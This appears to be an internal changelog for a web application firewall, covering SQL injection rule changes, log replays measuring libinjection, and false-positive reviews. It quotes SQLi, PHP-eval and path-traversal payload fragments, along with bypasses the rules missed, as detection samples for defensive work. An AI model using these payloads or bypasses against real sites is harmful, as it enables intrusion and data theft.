paths the legitimate share uses.

### SQLi gaps, 2026-11-18 (rules 301, 309, 319, 332)

**Why.** libinjection 4.0.2 was run over the query strings of ~8 days of
edge access logs on all 8 nodes (~96 M requests with a query): of its 2 057
hits, ~1 590 CFM already blocked or challenged; of the 463 that reached the
origin, ~200 were attacks and ~170 legitimate traffic it would have broken
(Jetpack's `token`, WooCommerce `;` filters, customers' search boxes). So
libinjection was not adopted then (`docs/ROADMAP.md` §1; re-measured per value
2026-12-19, "libinjection, re-measured" below); the attacks it caught
fell into a few shapes, each measured on its own over the same logs (8 nodes,
8 days): every match was an attack, none a legitimate request.

**Path and query only.** Every change below applies to the path + query
surface; the args+body surface is read exactly as before. A JSON or
minified-code body is one line, and its first `--` (`var(--wp--preset…)` in
every Gutenberg save) hides the rest of it from 301/309/319. Reading that
rest would put whole posts in front of block-tier, autoblock-armed rules,
and bodies are not in the access logs, so it cannot be measured. Rule 454 measures it since 2027-01-01 (below).

**What changed:**
- **`strip_sql_comments_query`** (then in `cfm_waf_util.lua`, now the engine's: the path + query strip
  of 301 / 309 / 319; the body keeps `strip_sql_comments`):
  - A comment ends at its parameter's `&`, and a `--` in the path at the `?`.
    A `--` used to strip to the end of the whole scan string, so
    `?x=--&id=1'+union+select+1,2,3` and `/index.php/--?id=1' union…` (PHP's
    PATH_INFO) read as clean (a bypass of the 301 block; the same for a `/*`
    in one parameter and its `*/` in a later one).
  - The scan string is decoded, so a delimiter may sit inside one parameter
    (`id=1'/*%26*/union select`): with a comment and a delimiter, the strip
    returns the per-part reading AND the whole-string one.
  - A MySQL / MariaDB executable comment `/*!NNNNN…*/` (`/*M!…*/`) keeps its
    content, which the server runs: `catid=0' /*!11110procedure*/
    /*!11110analyse*/ (/*!11110extractvalue*/(…` lost the very
    `extractvalue(` 309 looks for (several sites per node in the 8 days).
  - A `--` comment that ends a part leaves ` --` behind, so a detector can
    see that a comment closed the value; one the next line continues after
    (`1'--\nunion select`) is dropped whole, as before.
- **301 shapes, query only**: `' order by 3--` / `#`
  (after a value break: digit, quote, paren); `procedure analyse(` after a
  value break; the same-word tautology `') and ('x'='x`, `" or "a"="a`
  (`and` / `or` as whole words); `1 and 1=1` ending its parameter or
  followed by SQL punctuation; `utl_inaddr.get_host_address(` (Oracle).
- **332 tag `VAR_DUMP_MD5`** (332 reads the query only): the scanners'
  PHP-eval probe `${@var_dump(md5(631881373))};`, which calls no sink.

All ride families already armed at block (`WAF_SQLI`, `WAF_SQLI_LEXICAL`,
`WAF_RCE`), so they ban at threshold 1. That is deliberate: the fleet read
found only scanners.

**Fleet replay (before merge):** the deployed Lua and this change were run
side by side, with luajit on each node, over every request of the last 8
days whose path or query held a comment, a quote or one of the new shapes:
~2.96 M requests on the 8 nodes. 712 got a different 301 / 309 / 319 answer
(earth 161, titan 165, orion 204, virgo 95, qualityweb 76, mars 5, speedhost
5, rigel 1), and every one was an attack: the Joomla `com_streetguess`
`/*!11110procedure analyse*/` sweep, sqlmap campaigns (`') AND ('x'='x'
AND EXTRACTVALUE(…`, `ORDER BY 1-- -`, `UNION ALL SELECT`), Oracle
`utl_inaddr.get_host_address(` probes, a PhocaCart blind probe. No
legitimate request changed. Check of the replay itself: wherever it said the
deployed Lua blocks at 301, the log says `cfm_block`.

**Second replay, after the review fixes:** the same run over ~2.97 M
requests, now also timing every request on both versions. The same 712
requests changed, all attacks. No regression (no request the deployed Lua
caught at 301/309/319 that this change misses), no error. CPU: the SQLi part
cost ~2.3x the deployed one on average (tens of µs), from the new probe
patterns running on every query. Each now runs only once a plain find has
seen its keyword, which brings it back to the deployed cost (WooCommerce
filter URLs: 17 µs deployed, 17 µs now). The slowest requests were attack
payloads at 1-2 ms on both versions.

**Corpus** (`make waf-corpus --baseline`): 2 more attacks blocked at 301, no
benign sample changed. (A draft that also changed the body caught 11; the
other 9 were DVWA SQLi in POST bodies, given up with the body change.) One
white sample made the first `and 1=1` draft fire (`msg=1 and 1=1 is a very
basic mathematical operation`), hence the "ends the parameter" condition.

**Adversarial review (before merge).** An independent review replayed
~100 hand-picked query strings against main and this branch and found:
- **A CPU DoS, fixed:** the first `--` strip was a `%-%-[^\n]*\n` gsub, O(n²)
  on a run of dashes with no newline (8 KB of `-` cost ~0.5 s of worker CPU,
  1.6 s with the path). It is now a single pass of plain finds (7.5 ms, as on
  main), with a 64 KB guard in the strip test.
- **Bypasses, fixed:** a space added after the `/*!…*/` content split
  `union/*!all*/select` and `extractvalue/*!*/(`, which main caught. An empty
  executable comment is removed again, and a non-empty one gets two readings
  (with a space on each side, and glued).
- **The tautology** had no value-break gate, although its comment said so. It
  has one now. **332** needs 5+ digits (the scanners' random number), so a PHP
  forum search for `var_dump(md5(123))` passes.

**Residual:** SQL typed into a search box can still trip the new shapes
(`?s=top 10 order by 2--`, `?q=… where 1 and 1=1;`, `?s=SQL "procedure
analyse()"`). The 8-day replay found no such request on the fleet. A `--` in
a body still hides what follows it there; `' and 1=1
or …` followed by more words (it reads like that prose); `'nvOpzp; AND 1=1 OR
(<'">…` (a `;` before `and` is not a value break here). Tests:
cfm-edge's `modules/cfm_waf/tests` (`body.rs`, `fixtures/body_cfm.tsv`),
`scripts/tests/cfm_waf_sqlcomment_query_strip_test.lua` (the body strip
stays pinned by `cfm_waf_sqlcomment_strip_test.lua`).

### libinjection, re-measured 2026-12-19

**Why.** The 2026-11-18 run ("SQLi gaps" above) counted ~170 legitimate
requests libinjection would have broken, but never read them, and its
scripts and results were lost with the session that ran it. The "no" in
`docs/ROADMAP.md` §1 rested on that number alone.

**How.** libinjection v4.0.3 (commit `40946c5c`, built on each node from
GitHub, not vendored) ran over every edge access log the 8 nodes still
held: 16–19 Dec, about 2.5 days, 49.3 M requests with a query and 74.8 M
parameters. Each request was checked in two ways:
- **per value** (`v:`): each parameter decoded as PHP reads it (`+` is a
  space, `%XX` decoded), which is what a rule would see;
- **whole query** (`q:`): the decoded query string as one input. This was
  probably the 2026-11-18 method.

A hit is `O` when the request reached the origin (an upstream status is
logged) and `E` when the edge answered it (a WAF block, a challenge, a
ban). Only counts, parameter names, libinjection fingerprints and value
shapes left the nodes. The scripts are in
`scripts/waf_corpus/libinjection_scan/` (`run.sh` says how to run them).

**Whole query: almost all of the "false positives".** `q:xss` fired on
20,000+ ordinary requests that reached the origin (orion 4,766, earth 8,930,
mars 6,708, …). Its XSS detector reads `name=value` as an HTML attribute, so
a parameter named `filter`, `sort`, `order` or `limit` (an OpenCart listing,
a forum, a search page) is a "dangerous attribute". This is an artefact of
feeding it a query string. It says nothing about the values.

**Per value, reached the origin: 595 hits**, classified by hand from their
shapes and fingerprints. A hit is one flagged parameter, not one request: a
probe often trips several parameters of the same request (`option`, `view`,
`itemid`, `id`), while each legitimate hit below is about one request.

| | hits | what |
|---|---|---|
| CFM's own endpoints (`/__cfm_verify`, `/__cfm_challenge`) | 213 | the PoW answer `p` / `s` (`123--abc`, fingerprint `1c`) and probes of `next` / `c` / `m`; the daemon answers these, nothing to protect |
| fingerprint `1c` (a number, then `--`) | 30 | all legitimate: `utm_content` with `--` (17), a slug `newsid` (4), an admin `filter_model` `1.2-3---4` (7), a search `123--` (2) |
| fingerprint `n)on)` | 60 | a `token` of Jetpack's form (57 on one site's `/xmlrpc.php`, 3 on another site's `/`) |
| a cPanel `/cpsess…/` path | 1 | phpMyAdmin's `sql_query` |
| other legitimate, SQLi | 17 | WooCommerce `_category=a-b;c-d;e-f` (13, fingerprint `n;En;`, 13 clients), search boxes (4) |
| XSS | 13 | malformed URLs with HTML in a parameter (10), attacks (3) |
| **SQLi attacks CFM let through** | **261** | mostly a **bareword before `UNION ALL SELECT`** (`?lang=xyz union all select …`, fingerprints `nUEsc` / `nUEvc` / `nUEf(`: no quote, paren or number before `union`, close to the deliberate miss listed under rule 319's "Not covered", which avoids noun-phrase false hits) and Joomla-style boolean probes in `option` / `view` / `itemid` / `id` (`son),`, `n&1o(` …), in any parameter: `filter_size`, `srsltid`, `add-to-cart`, `room_type` |

For scale: per value, the edge already answered 12,774 libinjection hits
itself (`E`). So the 261 are about 2 % more attacks, in 2.5 days, on 8
nodes. Per value, XSS added almost nothing: 13 hits that reached the origin,
3 of them an attack.

**With four excludes** (skip `/__cfm_*` and `/cpsess…/` paths; ignore the
fingerprints `1c` and `n)on)`), per-value SQLi leaves **261 attack hits
(about 50 client and path pairs) against 17 legitimate requests**
(WooCommerce's `;` filter, search boxes) in 2.5 days fleet-wide. No `E` hit carried an excluded fingerprint,
so the excludes lost no attack the edge already saw.

**Limits.**
- 2.5 days, not the 8 of November.
- `O` / `E` is read from the access log. A request the WAF logged as
  logonly and let through counts as `O`.
- The bot / browser split is a UA regex.
- The classification is by hand, from shapes, not from the values.
- A hit counts a flagged parameter, not a request (above).
- The first `extract.awk` read a field from anywhere in the line, so a
  client's `CF-Connecting-IP` could plant a fake `host=` / `uri=`; it now
  reads fields only outside quoted values. No row of the 2.5 days carries
  such an address, so the counts above stand.

What it changes: `docs/ROADMAP.md` §1.

### libinjection, replayed against today's rules (2026-12-22)

**Why.** The 261 missed attacks above were counted before rule 334, which was
written for their most common shape. A replay of a node's kept access logs (SQLi, per value) sent every
flagged request that had reached the origin through the Lua WAF the node ran then, so
a rule added since counted. (Its script went with that Lua:
`edge-native/0014-waf-counting-rules/original/scripts`.)

**Result.** 8 nodes, 3 to 7 days of logs each, 49.4 M requests with a query,
75.7 M values: 12,785 flagged, 612 of them at the origin, 391 after the four
excludes above. Today's rules challenge or block 348. The 43 left:

| | values | requests |
|---|---|---|
| attacks (7 clients, 8 client and path pairs) | 20 | 13 |
| ordinary (a WooCommerce `_category`, a booking form, a media link) | 10 | 10 |
| one client, the same `and sleep (…)` query on all 8 node hostnames (most likely a test of rule 334) | 13 | 13 |

So libinjection would add little now, at nearly one ordinary request per
attack. What it would add, as candidate shapes for rule 334, measured for
false positives the same day with `sqli_shape_candidates.lua` (now in the same folder)
on the same nodes' logs and on 27,877 ordinary corpus values (under 6 KB).
Every hit that rules 301, 309, 319 and 334 miss was read (values masked): all
were attacks, and none of the ordinary values matched. One request of each
shape also passes the whole WAF as of 2026-12-22, 335, 336 and 10043 included.

| shape | missed by those rules: at the origin / a 403 for another reason | |
|---|---|---|
| `(case when (9=9)` | 4 / 55 | candidate |
| `concat(0x…` | 3 / 1 | candidate |
| `union select 'a'\|\|…`, `union select concat(0x..,(9*9),..)` | 2 / 0 | candidate: rule 334 left it out by omission (its operand closers have no `\|\|`, no nested parentheses) |
| `(select 9*9)` | 1 / 0 | candidate |
| `; and 9=9` | 3 / 0 | left out on purpose: `;` is no value break |
| `order by 9--` | 2 / 130 | left out on purpose: SQL typed in a search box looks the same (`?s=top 10 order by 2--`) |

**Decision (operator, 2026-12-22): rule 334 stays as it is**, the four
candidates included. They would have caught 9 requests that reached a site.

One request can hit two shapes. The looser forms do hit ordinary text ("in
which case when", "credit union selected", a crawler's `'.concat(x,'` from a
page's JS), so the closed forms matter. Not measured: request bodies, and
anything older than the logs kept.

**Not covered.** The replay has no per-vhost excludes, headers or bodies: 84 of
the 348 are blocks on one vhost whose WAF is excluded, so there they still
pass. One node's log held NUL bytes; the scan now reads such a file whole
(`grep -a`), where `run.sh` stopped at the first one and reported no error.

### libinjection, the week's end (2026-12-24)

**The week.** The scan of 2026-12-19, continued to 2026-12-24 (about 8 days
of logs, 8 nodes, SQLi per value, after the four excludes): 1,571 flagged
values reached the origin, in 220 host, path and client triples. The edge had
answered 29,666 others. **27 of the 1,571 look ordinary** (by shape, not by value):

| parameter | fingerprint | values | what |
|---|---|---|---|
| `_category` | `n;En;` | 16 | WooCommerce's `;` filter |
| `ust` | `1n(f(` | 5 | a signed media URL (`/Rets/GetRetsMedia.ashx`), new |
| `s`, `searchstr` | `n&nkf`, `1)o1` | 4 | search boxes |
| `katalima` | `no(no` | 2 | a booking form, new |

One more is unclear (`fields`, `E1)kn`). Neither new shape needs a fifth
exclude: nothing runs libinjection.

**Against today's rules**, over the logs still kept (4 to 8 days, 53.8 M
requests with a query), each flagged request sent through the Lua WAF its
node runs. Requests, not values, that reached a site:

| | requests |
|---|---|
| flagged by libinjection | 660 |
| another rule challenges or blocks it | 442, all on titan (see below) |
| only rule 334 does | 176 |
| **no rule does** | **42**: 17 attacks, 13 the `and sleep (…)` test query of the last section, 11 ordinary, 1 unclear |
| missed by libinjection, caught by rule 334 | 77 |

Outside titan, no request that rule 334 matches has reached a site since
2026-12-22, the day it went to `challenge_v2`. So the result of 2026-12-22
stands: libinjection would add 17 attack requests and 11 ordinary ones, and
rule 334 finds more that libinjection misses than the reverse.

**The 442 are not a rule gap.** They are requests rules 301, 309 and 319
block. One titan vhost has a whole-WAF exclude (since 2026-03-26), and of the
SQL-shaped requests that reached a site there on 23 and 24 December, 389 of
393 were on it. The other four were `order by 9--` in a parameter, the shape
left out on purpose above.

**Limits.** As above (no headers, bodies or per-vhost excludes in the
replay). Rule 334's matches were counted, not read again for false positives.

### FP review — rule 101 (`WAF_TRAVERSAL`), 2026-09-05

Six servers, 7 days: **11 507 hits**, ~2 300 IPs, **0 from Greece**, >95 %
Google Cloud; a 200-row sample was 200/200 scanner payloads (Vite
`/@fs/..%252f…/.env`, Astro `/_image?href=/../../../.env`; 168/200 target
`.env`), and every minority-country row was a scanner too. **0 FP.** The panel
ports enforce block-tier hits only (`PANEL_WAF_MODE = enforce`), so the
promotion denies there too; their section showed 0 hits (`waf_fp_hunt` is the
panel-side watch).

**Decision:** 101 promoted `challenge` → `block`. The `WAF_TRAVERSAL`
autoblock family is **held at 0** (`TRAVERSAL = 0`, in code and
`detectors.conf`): at threshold 1 this volume is ~330 six-hour bans and alerts
a day; arming is the operator's `TRAVERSAL = 1` (`DRY_RUN = 1` to preview). With
`RULE_101 = challenge` in `[waf]`, a request that also trips an earlier
challenge-tier rule is logged under that rule (first hit wins among equals).

### FP review — SQLi families, 2026-07

Six servers, `cfm.waf.log`:
- `WAF_SQLI` (301): 24 hits, 24/24 true positives (time-based, union and
  error-based SQLi against WP plugins, PrestaShop, Fuel CMS, a custom login).
  Promoted `challenge` → `block`.
- `WAF_SQLI_LEXICAL` (309): 188 hits, 188/188 true positives, dominated by a
  distributed error-based sqlmap campaign (`extractvalue(…CONCAT(0x7e…ELT…FLOOR(RAND()))`
  with case randomisation and `/**/`) that 301's DBMS-unique tier would have
  missed. Promoted `logonly` → `challenge`, then `block` on 2026-08-23 after a
  wider fleet burn-in.
- `WAF_SUPERGLOBAL` (318): 0 hits then; now `challenge_v2` (a WHMCS logout
  probe was the only 30-day hit).

**Residual risk:** 309 on an `admin-ajax` **POST** could break a plugin whose
XHR body carries a word-colliding token. None seen; if one appears, exclude
309 for that vhost or trim the token from its line in `configs/cfm-waf.rules`.

**Re-run this pass** for any family: grep `cfm.waf.log` per reason, group by
`host`+`uri`, classify each as legitimate app (FP) or attack (TP); promote
only on a clean window.

## Known gaps

- **Tokenizer-level SQLi / XSS evasions** (HTML5 mutation XSS, SQLi with no
  fixed token) slip past the substring detectors. libinjection, checked per
  value, catches some of them: 261 SQLi attack hits the edge let through in
  2.5 days against 17 legitimate requests before rule 334, 13 attack requests
  against 10 with it ("libinjection, replayed against today's rules";
  `docs/ROADMAP.md` §1). So a shape that passes gets its own measured rule.
- **A rule after a short-circuiting `block`** is never evaluated on that
  request, so it never appears in `also_rule_ids` (cost design; see the
  autoblock decision record).
- **Every rule can be switched off on one node** by its number (`RULE_<id> = disabled` in `[waf]`).
